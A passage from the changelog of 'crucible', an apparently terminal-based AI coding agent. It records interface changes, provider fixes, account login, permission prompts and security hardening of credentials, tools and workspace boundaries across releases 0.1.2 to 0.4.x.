  rest and puts it back, and on a short window the panel is measured first, so the
  call line and the queued prompt give way before a task does. The panel stands
  between turns as well; `/clear` puts it away and `/resume` brings it back.

### Fixed

- **An OpenAI model on a `ChatGPT` plan can run a tool again.** The finish of a
  response says nothing about why it finished, so crucible read that back off the
  list of items the finishing event repeats — a list the plan's backend sends
  empty, having already narrated every item in it. So every turn that asked for
  a tool read as a turn that had answered: the call was streamed and then
  dropped, the tool never ran, and the turn drew nothing at all. The stop reason
  is now what the response asked for as it went, which both services say the same
  way. Anthropic, Moonshot and an OpenAI API key were never affected.

- **A turn no longer ends because a connection went away between rounds.** A
  response that failed before it said a word is asked for again — twice at most,
  a quarter of a second before the first and half a second before the second —
  with `retrying` on the row above the box and <kbd>Esc</kbd> ending the wait.
  Most often it is the socket a provider closed while the tools ran, which is
  why it struck mid-conversation rather than at the first request. What it
  costs: up to three quarters of a second before a genuine failure is reported.
  A refusal about the request rather than the moment — a key without access, a
  model nobody serves, a response that did not parse — is still reported the
  first time, and an answer that had started arriving is never asked for twice.

## [0.4.0] - 2026-08-18

### Added

- **A call can say what it is for, and the question shows it.** `bash`, `write`
  and `edit` take an optional `description`, and it appears as a caption under
  the command or the path on the panel where you decide. What it costs: one row,
  and only where the call gave one. It is the model's own sentence, so it sits
  under what would actually happen rather than beside it — no tool reads it, and
  no rule weighs it.

- **A call can make its case at length, and `ctrl+e` opens it.** The same three
  tools take an optional `explanation`, a list of paragraphs, and the panel shows
  them under one row saying they are the model's words rather than crucible's.
  What it costs: nothing until you press the key, and the paragraphs are the
  first thing given up where the window is short. `↑` and `↓` read them where
  they run past the room there is, and `ctrl+e` again puts them away.

### Changed

- **A permission question is a panel, and its answers are words.** Where there
  is a keyboard it stands where the prompt box was: the tool and what the call
  is about over the frame, the command or the path inside it, and the three
  answers said in full — `↑` and `↓` move the mark, `enter` takes it, `1`, `2`
  and `3` answer directly, and `esc` refuses. What it costs: thirteen rows of
  the window while it is up. A redirected run, and a window with no room to
  stand one in, are asked a row at a time as before. What it leaves in the
  transcript is nothing: a yes is followed by the call's own result, and a no
  comes back as that call's result too.

- **Every key is spelled with a plus.** The tips under the welcome say `ctrl+c`
  where they said `ctrl-c`, and so does the offer to leave, which puts them in
  the spelling `shift+tab` was already in. What it costs: nothing but the two
  words, and no binding moved.

### Fixed

- **A question about several commands shows the line that was sent.** Asked
  about `cargo fmt --all && cargo test`, the prompt said
  `cargo fmt --all, then cargo test` — a paraphrase, and one that reads as two
  commands where `&&` runs the second only if the first worked. It now shows the
  line as it arrived, operators and all. What it costs: nothing to a rule, which
  is still matched against each command on the line rather than against the line.

### Internal

- **The 400-line ceiling on a pull request reports instead of blocking.** A line
  count is a proxy for how much a reader can hold at once, and at this age it
  was measuring the wrong thing: most of what arrives is a whole module, which
  `-D warnings` makes indivisible, so the ceiling kept sending back changes
  whose only fault was the size of the thing they added. The job, the count and
  the two labels all stay and the number is still printed on every pull request
  — what is switched off is the verdict, and switching it back on is one line in
  the workflow. The rule meanwhile is the one the count stood for: a pull
  request has one reason to change.

## [0.3.0] - 2026-08-18

### Added

- **A prompt typed while a turn runs is named under the working row.**
  `Next: <what you typed>` stands directly beneath it, so a line that left the
  box on `Enter` is acknowledged then rather than minutes later when its own
  turn starts. What it costs: one row, and only while something is waiting. On
  a window too short for everything over the box it goes after the call line
  and before the row saying a turn is running at all.

- **A cut result gives the rest of itself back, and `ctrl+o` opens it.** A row
  that had no room for what a tool said now names the key beside the count —
  `(+128 lines · ctrl+o to expand)` — and the key stands every result cut that
  way where the prompt box was, newest first, under the line of the call each
  answers — whether or not a turn is running, and a view opened under one is
  still open when the turn ends. What it costs: half a mebibyte held at most,
  oldest dropped first, so a long session costs what a short one does; and a
  view standing under a turn holds what had been cut when it opened, so results
  arriving underneath wait for the next press rather than sliding the rows being
  read down the screen. `esc` or the same key again closes it and leaves nothing
  behind.

- **A click opens the one result the row it landed on offered.** Where
  `output.mouse` is `click`, the row that named the key is also a row you can
  point at, and the view that comes up stands that call's output alone rather
  than every result cut this session. What it costs: nothing beyond what that
  setting already costs, which is the wheel.

- **A change to a file is shown rather than counted.** `edit` and `write` draw
  what they did under the call: the lines that went, the lines that came, and a
  few either side, each at the number the file gives it. What it costs: up to 64
  rows of the window per call, and a change longer than that says on the row
  above how much of it you are not looking at.

### Changed

- **A tool call keeps its colour once it has been written out.** The mark and
  the tool's name are in crucible's own colour, the arguments in brackets beside
  them are toned down, and the line hanging under the call is toned down whole —
  above the box while the tool is out, and in the transcript after. A failure's
  `✗` is the one thing on that row left in your terminal's own foreground. What
  it costs: nothing on a terminal without colour, where the same rows are the
  same characters they were.

- **The transcript is a column of blocks with a blank row between them.** What
  was asked, what was answered, each call and the line hanging under it: one
  block each, parted by a row of nothing, and the prompt box stands off the last
  of them the same way. A result still hangs directly under the call it answers,
  because the two are one block. What it costs: a row per block of the window
  and of a redirected run's output, and a session piped to a file now has blank
  lines in it where before it had none.

### Fixed

- **A long answer no longer draws slower the taller the window is.** Each piece
  of streamed text redrew every live row, and the live region was a whole screen
  tall, so a 5,400-character answer wrote 1.1 MB to the terminal on a 40-row
  window and more on a 60-row one. Only the row still being written to can
  change, so only that row is redrawn now: the same answer writes 72 kB, and
  costs the same on a tall window as on a short one. What it costs: a resize
  mid-answer re-wraps only that row rather than the last screenful — the rest
  was written into scrollback at the width it was written at, and reflowing
  scrollback belongs to the terminal.

- **The prompt box stops disappearing under each tool result.** A result is rows
  crucible composed rather than text that arrived, and the frame that writes one
  ends the live region to make room above it — which took the box down with it
  and wrote nothing back. It came back only on the next tick of the working row,
  so a turn full of calls read as a box flickering in and out a quarter of a
  second at a time. The frame now puts back whatever was standing under the
  tail. What it costs: one more frame per result, and none at all between turns,
  where nothing is standing.

- **The screen stops blinking while an answer arrives.** Every redraw erases the
  live region and writes it again, and a terminal was free to paint in between —
  so the more of the window a turn filled, the more of it flickered, once per
  delta and again under every tool call. Each frame is now bracketed as a
  synchronized update, which holds the picture until the whole of the next one
  has arrived. What it costs: two escape sequences per frame, ignored by a
  terminal that does not implement the mode, and nothing at all on a redirected
  run.

- **OpenAI on a ChatGPT plan answers again.** Every turn signed in with a
  subscription rather than an API key was refused with
  `HTTP 400: Unsupported parameter: max_output_tokens` — the backend a plan is
  served by does not implement that field and refuses the whole request over it.
  It is now sent only to the published API, and the plan's own ceiling applies
  on the other address. Refusals from that backend also read as the sentence
  they state rather than as the line of JSON around it. What it costs: on a
  plan, `maxTokens` no longer bounds a turn's generated tokens; nothing bounded
  them before either, since no such turn ever reached the model.

## [0.2.0] - 2026-08-17

### Added

- **A running turn says so, says how long it has been running, and says what it
  has cost.** One row between the answer and the box — a mark that turns, the
  word for what is being waited on (`thinking`, `writing`, `running`,
  `interrupting`), a clock counting from the moment the prompt was sent, and
  `↓` with the tokens the model has produced so far, added up across the turn
  and written the way it would be said — `840`, `1k`, `1.4k`, `128.4k`.
  A still screen and a hung one no longer look alike, and a turn that is getting
  expensive says so while there is still time to stop it. What it costs: three
  rows of the window while a turn runs, given up by the turn's own output, and
  dropped whole on a window with no room for them. The count appears only once
  the provider has reported one, so the first response of a turn shows none.

### Changed

- **Esc stops a running turn, and Ctrl-C belongs to the prompt in both loops.**
  Ctrl-C throws away the line typed so far and, against an empty box, offers to
  leave on a second press within two seconds — the same while a turn runs as
  between turns, rather than a key that had to be relearned at the moment there
  was something to lose. What it costs: Ctrl-C no longer stops a turn, so
  reaching for it out of habit clears the line instead, and twice against an
  empty one ends the session. The row under the box now reads
  `(enter queues it · esc to interrupt)`.

- **A tool call reads as the tool and what the call is about.**
  `● Read(src/main.rs)` rather than `read {"path":"src/main.rs"}` — each tool
  names the one argument a person would recognise its call by, and the result
  hangs under `└` off the mark that opened the call. Both marks, the `✗` on a
  failure and the `…` that says a line was cut come out of the `glyphs`
  setting, so `ascii` draws the pair as `*` and `+`. What it costs: any other
  argument is no longer on the row, and a call nobody could read is drawn as
  the bare tool name.

- **A call's line is written when its tool answers.** The line and the result
  hanging under it reach your scrollback one after the other, so nothing the
  turn did in between can come to stand between the two. What it costs: nothing
  about a call is written until it has finished, so a slow tool leaves the
  transcript still while it runs — the row above the box is what says a call is
  out.

- **A call stands above the box while its tool is out.** Its line waits there
  with the mark pulsing and lands in the transcript the moment the tool answers
  — the same words in the same columns, with the motion gone — so a call still
  running is told from one that has finished without reading the clock. What it
  costs: two more rows of the window while a tool is out, given up before the
  working row on a window too short for both.

- **The mark between the halves of a line comes out of the `glyphs` setting.**
  What `/clear`, `/resume` and `/model` stand between the two things a row says
  is `·` where the terminal draws it and `-` under `ascii`, rather than a
  character chosen once and left. What it costs: those rows read differently
  under `ascii` than they did.

- **The listing a run with no keyboard gets is drawn out of the same setting.**
  What `/login`, `/logout` and `/model` put between the line to type and what
  typing it reaches is `—` where the terminal draws it and `--` under `ascii`.
  A piped run is the one most likely to have the setting turned down, and it
  was the one being handed a character its terminal had no glyph for.

- **The sign-in draws every mark out of the `glyphs` setting.** The box a key is
  pasted into stands one `•` per character where `ascii` now stands a `*`, the
  sign-in's own paste box takes the prompt's `›` and hides behind the same mark,
  and the `—` between an account's plan and what taking that row does is `--`
  under `ascii` — as is the one on the row that says a sign-in is waiting. These
  are the rows somebody reads while handing over a credential, and they were the
  ones still drawn from characters chosen once and left. What it costs: those
  rows read differently under `ascii` than they did.

- **The effort ladder names its keys out of the same setting.** The row under
  the track reads `←/→ to adjust · enter to confirm · esc to cancel` where the
  terminal draws it and `</> to adjust - enter to confirm - esc to cancel` under
  `ascii`, and the mark between `Effort` and the model above it goes the same
  way. That row is the whole of what says which keys work at a ladder, so it was
  the worst one to be drawing two hollow squares on. What it costs: it reads
  differently under `ascii` than it did.

- **The last four marks drawn outside the setting now come out of it.** The `›`
  a permission answer is typed after, the `›` a piped run's prompt is typed
  after, the `·` in `(enter queues it · esc to interrupt)` under the box, and
  the `·` between a provider and where its key came from on the opening screen
  are `>`, `>`, `-` and `-` under `ascii`. Two of those are the prompt itself,
  on the rows a session stops at until somebody answers. Every mark crucible
  draws now comes out of the same set as the border, and
  `docs/configuration/configuration.md` lists them. What it costs: those rows
  read differently under `ascii` than they did.

### Removed

- **A release no longer carries `budgets.json` or `budget-environment.txt`.**
  Those are shared-runner trend numbers rather than the quiet-machine reading a
  release is decided on, and they stay on the workflow run that produced them,
  where that is plain. The bench still runs on the release path and a probe
  over its limit still stops the tag. What it costs: anything fetching either
  file by name from a release finds nothing. The archives, `install.sh`,
  `uninstall.sh` and `SHA256SUMS` are unchanged.

## [0.1.13] - 2026-08-16

### Added

- **`edit` can make several changes to a file in one call.** `edits` takes a
  list of `find`/`replace`/`all`, made in order, each looking at what the one
  before it left — ten changes to one file were ten turns. If any of them
  cannot be made, none is, and the answer says which one stopped the call.
  What it costs: nothing to a call that sends `find` and `replace` as before,
  and sending both shapes at once is now refused rather than half-read.
- **`grep` can return the lines around each match.** `context: n` gives up to
  twenty either side, the way `grep -C` does, so reading what surrounds a hit no
  longer costs a whole file through `read`. Context lines carry dashes where a
  match carries colons, and `limit` still counts matches only. What it costs:
  nothing to a call that does not ask for it, and `mode: "files"` ignores the
  argument since a list of names has nowhere to put a line.
- **`grep` can search for text rather than an expression.** `fixed: true` reads
  `pattern` as the exact characters to find, so anything copied out of a file
  goes straight into the call. `[dependencies]` is a character class to an
  expression and `unwrap_or(` is not an expression at all; escaping either by
  hand costs a turn whichever way it goes wrong. What it costs: nothing to a
  call that does not ask for it.

## [0.1.12] - 2026-08-16

### Changed

- **`/clear` starts a new session instead of emptying the one in hand.** The
  session you were in is finished and stays on `/resume`'s list, so what was
  said in it can be picked up whole rather than coming back with a hole where
  the clear was. What was allowed for the rest of the session goes with it, and
  so does the record of what has been read, since both belonged to the session
  left behind. What it costs: a `/clear` leaves a second log in the session
  directory rather than none, a call allowed for the rest of the session is
  asked about again after one, and so is a `write` to a file already read. No
  session log holds a line saying it forgot any more; one written by an earlier
  crucible still replays from that line rather than from the top.

- **`/resume` empties the record of what has been read.** The files remembered
  were read in the session being left, and the one picked up saw none of them,
  so `write` asks for the read again rather than replacing a file on another
  session's word. What it costs: the first `write` to a file after a `/resume`
  spends one `read` call, even if the session picked up is the one that read it.

## [0.1.11] - 2026-08-16

### Added

- **`grep` can answer with the names of the matching files.** `mode: "files"`
  names each file holding a match once and stops reading that file there, so
  asking where something lives no longer costs a wall of lines — and is faster
  than the search that returns them. What it costs: in that mode `limit` bounds
  files rather than matching lines, and a `mode` outside the two words is
  refused rather than quietly read as the default.

- **`glob` can answer newest first.** `sort: "modified"` orders the listing by
  modification time instead of by path, which is what finds the files a project
  has been working on rather than the ones whose names sort first. The order
  also decides which paths a `limit` keeps, so a capped call returns the newest
  matches rather than the lowest ones. What it costs: that mode reads each
  matching file's modification time, which the default does not, and a `sort`
  outside the two words is refused rather than quietly read as the default.

### Changed

- **`write` refuses to overwrite a file the session has not read.** A file the
  agent has read, or wrote itself, it may still replace; anything else comes
  back as a failure telling it to read the file first, and the turn continues.
  What it costs: a model that used to guess a path and replace whatever was
  there now spends one `read` call first, and a file another program wrote
  during the session is no longer silently discarded.

### Documentation

- **The tools have a topic of their own.** `docs/tools/` says what all six hold
  themselves to — the workspace boundary, the 30000-byte answer and what each
  tool prints when it reaches it, and why a failed tool is not a failed turn —
  then covers the three that name a file, including the read `write` now
  requires before it will replace one. Until now that surface was a six-row
  table in getting started and nothing else.

- **The topic covers the two tree walkers and the shell.** What `grep` and
  `glob` both skip and why they can never disagree about it, the two search
  modes and the two listing orders including which paths a `limit` keeps under
  each, and for `bash` the built environment a command starts with, the notes
  that say how one ended, and why it is asked about in every mode but
  `fullAccess`.

## [0.1.10] - 2026-08-16

### Internal

- **Routine dependency updates.** ureq 3.3.0 to 3.4.0, thiserror 2.0.19 to
  2.0.20 and clap 4.6.5 to 4.6.6, each through the usual gates including the
  advisory scan. No behavior changes.

## [0.1.9] - 2026-08-16

### Changed

- **A run with several usable credentials opens with nothing selected.**
  Exported keys, stored API keys and account logins all count, and where
  nothing chose between them crucible used to refuse to start; it now opens
  with no provider, model or effort preselected and says `Warning: No provider
  selected. Use /model to select a provider and model.` What it costs: a
  machine that was previously stopped by the error is now one `/model` away
  from a turn, and a fresh machine opens asking what to use rather than
  guessing. A remembered provider whose credential is gone opens dormant
  instead of falling through to another vendor's key.

- **The opening names the active credential source under the card.** A quiet
  row says which non-secret source signs requests — an environment variable
  named, a stored API key, or a stored account login — so an inherited
  environment key never reads as a stored login `/logout` could remove.

- **A stored subscription counts as an available credential at startup.** A
  machine whose only authentication is a ChatGPT or Kimi Code account login
  opens on that provider rather than being told nothing is set up.

- **Startup makes crucible's home owner-only before reading it.** The
  configuration's permission bits are tightened where they are wider; its
  contents are never written at startup.

- **Typed-ahead prompts and redirected input are bounded.** Up to 64 finished
  prompts and 1 MiB of their text wait behind a running turn; past either
  bound, Enter leaves the line in the box and the row beneath it says why. A
  redirected line past 1 MiB is refused with an error instead of being
  retained.

- **`/login` now authorizes subscription accounts as well as API keys.**
  ChatGPT offers browser PKCE with a paste-back fallback and device-code
  login; Kimi Code offers device-code login. Both write renewable credentials
  to the protected store, and a stored account login outranks an environment
  key inherited from the shell. Logging in no longer chooses a model for the
  session — `/model` remains the explicit choice. Anthropic stays
  API-key-only.

- **`/logout` removes stored credentials without claiming the environment.**
  It names an inherited variable as what keeps a provider authenticated and
  says the shell is where that one is unset; removing the active provider's
  last stored credential signs the session out instead of leaving it looking
  configured.

### Internal

- **Turn events and the release cache are bounded.** The channel a turn
  reports on holds two events and adjacent deltas already waiting are drawn as
  one batch, so a provider that outruns a slow terminal meets backpressure
  instead of growing process memory; a terminal failure now also cancels the
  in-flight provider. The cached release answer is read under a 128-byte
  ceiling and replaced atomically through an exclusively-created sibling.

### Documentation

- **The docs and rules files caught up with account login and the wider
  `/model` panel.** `/login`'s ChatGPT and Kimi Code routes were still
  described as listed but not connected, `/model` as offering only the in-force
  provider's models, and `/effort` as always offering all five rungs; the
  panel itself said the choice was written down for this workspace when it goes
  to the user configuration and holds for every run. Each now reads the way the
  shipped commands behave.

## [0.1.8] - 2026-08-15

### Changed

- **Session discovery uses a private fixed-size index.** The first frame no
  longer enumerates the session directory, so startup stays flat as recordings
  accumulate. A directory of logs written before this release is indexed once,
  after the first frame of the first run that starts or continues a session —
  until then its welcome list is empty; no log is moved or rewritten.

- **The benchmark probes measure the shipped binary through a real terminal.**
  The startup probes spawn `crucible` behind a controlling pseudo terminal,
  the RSS budget runs a twenty-turn session against a loopback provider, and
  the render burst drains a bounded kernel pipe — so the budgets now cover
  escape assembly, raw input and process memory rather than in-process
  stand-ins. The stream budget also requires the sustained rate to hold at
  least half the opening rate.

## [0.1.7] - 2026-08-15

### Added

- **Releases ship an installer and an uninstaller.** `scripts/install.sh`
  verifies the published checksum before replacing an existing binary, and
  `scripts/uninstall.sh` preserves configuration and sessions unless
  explicitly asked to purge them.

### Changed

- **Release builds are pinned, smoked and attested before publication.** Linux
  artifacts now build in a digest-pinned CentOS Stream 9 image, making the
  documented glibc 2.34 floor a build input rather than a property of
  whichever runner image is current. rustup is bootstrapped from
  a versioned, checksummed installer, the built archive passes the smoke gate
  pre-publish, and the release attests its binaries and ships `install.sh`,
  `uninstall.sh` and `budgets.json` as assets.

- **Terminal paste input is bounded before parsing.** Bracketed-paste reporting
  is disabled; immediately ready plain characters are inserted and redrawn as
  one bounded run, while embedded newlines submit just as if they were typed.
  A prompt retains at most 1 MiB of text, and what would cross that is refused
  with a note under the box rather than flooding the input path.

- **The welcome card no longer names a model.** Provider, model and effort stay
  on the live prompt status, where `/login`, `/model` and `/effort` can update
  them instead of leaving stale selection details in terminal scrollback.

- **`/model` offers every provider's models, under their product names.** The
  panel and the piped listing hold all three providers rather than only the one
  in force, and taking a row of another provider moves the session to it.
  MoonshotAI's models read K3, K3-256k, K2.7 Coding and K2.7 Coding Highspeed
  beside the wire identifiers a configuration carries, and the Kimi models take
  low, high and max — the only rungs `/effort` offers for them.

### Internal

- **Subscription logins are registered at the wiring boundary.** The binary's
  one closed list pairs each account login with the fixed audience its tokens
  are issued for, and a stored subscription now resolves to that address when
  a run names its provider and no key is set; nothing at the prompt writes one
  yet.

- **The smoke gate verifies checksums exactly and enforces the glibc floor.**
  `--offline` is renamed to `--no-provider`, a local tarball can be checked
  against `--checksum HEX`, a published artifact must match exactly one
  SHA256SUMS line, and requiring more than glibc 2.34 fails the release.

- **Every crate in the workspace is marked unpublished.** `publish = false` in
  each manifest turns an accidental `cargo publish` into an error; releases
  ship as tag-pushed GitHub Releases and nowhere else.

- **The OpenAI provider names its subscription endpoint.** The fixed address a
  `ChatGPT` subscription credential is served at sits beside the API-key one;
  which of them a credential uses stays with the wiring that hands it over.

- **OpenAI account login joins Kimi at the provider-neutral boundary.**
  `ChatGPT` sign-in offers browser PKCE with a loopback callback and a
  paste-back fallback, plus device authorization for headless terminals;
  nothing in the binary calls it yet.

- **The auth crate has its first account-login implementation.** Kimi's device
  authorization flow logs in through a browser and renews through the protected
  store; nothing in the binary calls it yet.

- **Account login has one provider-neutral boundary.** Login methods expose
  bounded, cancellable updates without making the TUI or credential store know
  which authorization protocol a provider uses.

- **The protected credential store is provider-neutral.** Its versioned,
  bounded document can retain API keys and renewable account credentials
  without exposing either secret kind through parsing or diagnostics.

- **Providers share one process-wide connection pool.** Replacing a provider
  keeps established HTTP connections instead of constructing another pool.

- **Provider transports own one serialized request.** Headers and body can move
  into cancellable setup without cloning transcript-sized data.

- **Credentials carry opaque response-redaction material.** Provider adapters
  can remove an applied secret from untrusted diagnostics without gaining an
  accessor to the credential itself.

### Fixed

- **Switching models drops the rung chosen for the previous one.** A rung is a
  property of one model's ladder, so `/model` now lifts
  `providers.<provider>.effort` out of the file when it writes a new model
  rather than letting the old rung bind the new one; a file it cannot be
  lifted out of without rewriting is left alone, with a message saying what to
  remove by hand.

- **Release discovery has a ten-second absolute lifetime.** DNS, response
  headers and a body that starts but stalls can no longer retain its detached
  startup worker indefinitely.

- **Provider DNS retains no unbounded request body.** Resolution has a
  five-second deadline; if the platform lookup outlives it, later provider
  requests fail fast until restart instead of accumulating resolver threads.

- **Cancelling interrupts model-request setup.** DNS, connection, TLS and
  response-header waits retain at most one process-wide worker and request body,
  which replacements must reap before sending another request.

- **HTTP failures no longer repeat configured request URLs.** Diagnostics keep
  the failure kind without exposing a query or path that may carry a secret.

- **Provider refusals cannot echo credentials.** Applied secrets are removed
  from transport and HTTP failure diagnostics, and cancelling interrupts a
  refusal body that is still arriving.

- **Provider stream errors cannot echo credentials.** The same request-bound
  filter now covers framing and vendor error events inside successful HTTP
  responses.

- **Grep retains one global match bound.** Parallel workers add directly to the
  ordered result instead of keeping an additional batch per worker.

- **Tool results share one 4 MiB turn boundary.** A result that would cross it
  is replaced with a bounded failure, later calls are still answered, and the
  turn stops instead of retaining unbounded tool output.

- **A turn has cumulative provider-work limits.** It stops after 32 provider
  responses, 128 tool calls, or 16 MiB of retained response data instead of
  allowing a hostile provider to keep the turn and process growing forever.

- **Provider responses are cumulatively bounded and stop is terminal.** One
  response may retain at most 8 MiB of text, 1 MiB of tool arguments, 128 tool
  calls and bounded call metadata; any delta after stop is a protocol failure.

- **Provider events have a tighter allocation bound.** One malformed or
  oversized server-sent event is refused after 1 MiB instead of being allowed
  to retain 8 MiB before cumulative response checks can run.

- **Moonshot requests avoid an intermediate JSON tree.** Transcript messages
  are written directly into the outbound body and failed-result prefixes no
  longer need a second allocation.

- **OpenAI requests avoid an intermediate JSON tree and honor their output
  ceiling.** Transcript items are written directly into the outbound body, and
  the generated-token limit is sent as `max_output_tokens`.

- **Anthropic requests use one outbound JSON allocation.** Transcript messages
  are written directly into the request body instead of first building an owned
  JSON tree, reducing peak memory as sessions grow.

- **Provider requests no longer clone the transcript.** The runner lends its
  transcript and cached tool schemas through the synchronous request boundary,
  removing one session-sized allocation from every provider pass.

- **Domain diagnostics no longer print transcript or tool contents.** `Debug`
  output for prompts, answers, tool calls, arguments and results keeps only
  structure and explicit redaction markers.

- **Slow refusal bodies now obey their ten-second whole-read deadline.** A peer
  that keeps trickling bytes can no longer hold the provider thread far beyond
  the advertised limit.

- **Authenticated model requests no longer follow redirects.** A 3xx response
  is handed back to the provider as a refusal, so it cannot choose a second
  recipient for an API key or another credential.

- **Provider addresses cannot disguise or print a credential-bearing target.**
  Endpoint parsing rejects user information and fragments, validates the exact
  host before permitting loopback HTTP, and redacts paths and queries in
  diagnostics.

- **Concurrent user-setting changes no longer overwrite one another.** A
  private lock now spans the bounded reread and atomic commit; a busy file is
  reported after five seconds instead of silently losing another process's
  update.

- **User configuration replacement is private and atomic.** Changes prepare an
  owner-only, exclusively created sibling and commit the complete document, so
  a planted temporary link cannot redirect a write or expose partial contents.

- **Configuration documents have a 1 MiB input limit.** An oversized user or
  workspace file now fails before JSON parsing instead of choosing an unbounded
  startup allocation.

- **Both workspace configuration filenames are non-authority layers.** They may
  narrow policy, but settings that allow calls, widen filesystem reach, select
  credentials or redirect requests are read only from the user configuration
  outside the checkout.

- **Permission questions offer once or session.** Durable `allow` rules now
  have to be written deliberately in the user configuration outside a
  checkout. The former `always` answer wrote authority into a conventional
  local filename that a repository could still commit.

- **Command cleanup is bounded and reaches descendants.** Output readers poll
  for cancellation, every failure path stops and reaps the command scope, Unix
  uses process groups, and Windows attaches a suspended child to a kill-on-close
  job before it can run. Narrow command rules also fail closed on interpreters,
  launchers, shell grammar and computed program names.

- **Edits are bounded, cancellable and atomic.** `edit` refuses non-regular,
  non-text, source or resulting files above 1 MiB, notices cancellation while
  reading, and commits the complete replacement without a truncated interval.

- **Whole-file writes commit atomically.** `write` prepares and flushes a
  private sibling before replacing the destination, preserves an existing
  mode, and refuses a destination whose file identity changed before commit.

- **Grep is globally bounded and cancellable inside every file.** Parallel
  workers share one ordered match bound, partial-file names are capped, and a
  no-match file now notices cancellation before reaching its end.

- **File reads have bounded input and output.** A huge line is consumed in
  fixed-size blocks, answers stay within 30 KiB, and cancellation interrupts
  scans through large offsets.

- **Workspace paths stay confined while the tree changes.** Unix operations
  descend through held descriptors, Windows validates the final opened handle,
  missing-parent proofs retain their intended leaf, and non-directory roots are
  refused before a tool can use them.

- **Private credential files on every supported platform.** The auth directory,
  store, partial write and lock are owner-only on Unix and Windows; existing
  permissions are tightened before a credential is read.

- **Credential-store input bounds.** A malformed key now refuses the complete
  store instead of silently disappearing, and stores above 64 KiB fail closed
  before they can choose startup memory.

## [0.1.6] - 2026-08-14

### Changed

- **The screen names the vendor before the model.** The welcome card and the row
  under the prompt box both read `provider/model` now — the shape `--model`
  takes back — because a model name says which model and never whose, and a
  machine holding keys for two vendors could not tell which one a turn was going
  to. The row is read off the provider the next turn would reach, so `/login`
  mid-session moves it.

## [0.1.5] - 2026-08-14

### Added

- **`provider` in the configuration says which provider to ask.** The one
  setting that chooses a vendor, written where `--model` is not naming one.
  `/model` and `/login` write it, so a machine holding a key for two vendors
  answers the question once rather than at every launch. It is refused in
  `.crucible/config.json`, the file a clone carries, for the reason
  `providers.<name>.baseUrl` is.

- **A session knows which model it is and how hard it was asked to think.**
  Both go into the prompt before every turn, so asking crucible what it is gets
  the model on the request rather than whatever the model was trained to say —
  and the answer keeps up with `/model` and `/effort` instead of describing the
  turn the session opened with.

### Changed

- **`providers.<name>.model` no longer decides which provider is asked.** It is
  what to ask that provider *for*, and reading it as a choice of provider sent a
  machine holding two keys to whichever vendor a model had been picked for
  earlier, with nothing on screen saying so. If that is how yours was being
  settled, set `provider` — the sentence a two-key machine gets now names it.

## [0.1.4] - 2026-08-14

### Removed

- **A run with no key no longer opens on the login panel.** 0.1.3 stood it in
  front of the first prompt; what a first run gets back is the screen every other
  run starts with — the welcome, the warning naming `/login` and `/model`, and
  the box. The warning was already the whole answer, and a panel in front of it
  asked a question before saying where you were.

### Changed

- **`/effort` offers the rungs the model in force serves, and no others.** The
  ladder was crucible's five whichever model was being asked, so a session on
  `claude-haiku-4-5` could walk to a rung its vendor has never served and read the
  refusal a keystroke later. Each model now carries what it takes: three rungs on
  MoonshotAI's K3, four on `gpt-5.5`, none at all on the two Kimi coding models
  and on `claude-haiku-4-5`, which are told so rather than offered a ladder. Only
  the offer narrows — `--effort` and `/effort <rung>` still go to the vendor, and
  a model this build has not heard of is offered all five.

- **MoonshotAI's models are named the way the console crucible asks spells them.**
  `/model` offered `kimi-k3` and `kimi-k2.7-code`, which are the open platform's
  names; the coding console is what crucible asks by default and it serves `k3`,
  `k3-256k`, `kimi-for-coding` and `kimi-for-coding-highspeed`. Picking one off
  the list reached a name that console does not serve. A key from the open
  platform sets `providers.moonshot.baseUrl` and types the longer name, as before.

- **What the next turn is asked of moved under the prompt box.** The model and the
  rung it is asked on sat on the welcome card, which is scrollback the moment the
  next thing is drawn — so `/model` and `/effort` changed what a session was doing
  and left the card saying what it used to do. The row under the box is redrawn
  every keystroke and now carries both at the end away from the mode. The card
  still names the model the session opened with.

- **`/login` asks how you pay, not which vendor.** Three ways: OpenAI's ChatGPT
  Plus, Pro, Business and Enterprise plans, MoonshotAI's Kimi Code, and a console
  account billed by API usage. The two plans are listed but not connected yet and
  say so when chosen; the console account is what works today and asks whose
  console before opening the box. Somebody paying for a plan and somebody holding
  a console key were never the same person, and one panel over vendor names asked
  them the same question.

- **A provider that fails a response without naming a reason says where to look.**
  `openai: error: the provider reported a failure and did not say what` was what
  a turn ended with, and there was nothing to do with it. A `"error": null` under
  the response was being read as an error rather than as the absence of one, so
  the status and the reason the response carried went unread; where there is
  genuinely nothing, all three providers now say to check that the model serves
  what was asked of it.

- **`/effort` draws a ladder instead of a panel.** One track with the five rungs
  written under it, `Faster` at one end and `Smarter` at the other, walked with
  the left and right arrows. The panel spent two rows on each rung under a
  three-row paragraph and came to twenty-four rows — the whole of an 80×24
  window, for five words. The ladder is nine. It also asks which model is being
  asked first, and sends a session with none to `/model`.

- **A panel left with escape writes one line, not its whole list.** `/login`,
  `/logout`, `/model` and `/effort` all fell through to their list of rows when a
  panel was escaped, so saying "not this" put three or five rows of it into the
  scrollback anyway. Escape is an answer now, and what it leaves is one line
  saying the question was dropped — `cancelled, no rung taken` and its like. A
  window with no room to stand a panel in still gets the rows, which is the one
  case they were for.

- **`/login` and `/logout` say what they do rather than what crucible stores.**
  "Sign in with your provider account" and "sign out from your provider account".
  The old rows named a key, which is one of the ways in and not the question the
  row is read to answer.

- **`/model` and `/effort` stop naming the file they wrote to.** It is the same
  file every time and crucible chose it, so a session reporting it on every model
  and every rung was reading its own bookkeeping out loud. The path still appears
  where the write *fails*, which is the case you have to know about.

## [0.1.3] - 2026-08-14

### Added

- **A run holding no key for any provider opens on the panel that takes one.**
  Before a first prompt is read, so a machine with nothing set up reaches a turn
  without knowing `/login` exists. Escape skips it and leaves exactly the session
  every other run starts with; a run reading a prompt down a pipe never sees it.

### Changed

- **A key given to `/login` is what the next turn is sent with.** The session is
  set up with that provider where it stands, rather than writing the key down for
  a run you had to start yourself, and the model and rung your configuration
  names for it arrive with the key wherever nothing has chosen one yet. What a
  flag or a panel already answered is left alone.

## [0.1.2] - 2026-08-14

### Added

- **`/effort` picks a rung mid-session.** On its own it stands a panel over the
  five, `/effort <rung>` takes one outright, and either way it applies from the
  next turn and is written down beside the model. All five are offered wherever
  you are: which of them a model serves is its vendor's answer, and a rung
  crucible filtered on your behalf would be a guess about somebody else's
  documentation.

- **`--effort` says how hard to think.** One of `low`, `medium`, `high`, `xhigh`
  or `max`, on every turn of the session, with `providers.<name>.effort` saying
  it once for a provider and the flag winning where both do. Left off, crucible
  asks for no rung at all and the vendor's own default for that model applies —
  which is what keeps a rung nobody chose from reaching a model that does not
  take the field.

## [0.1.1] - 2026-08-14

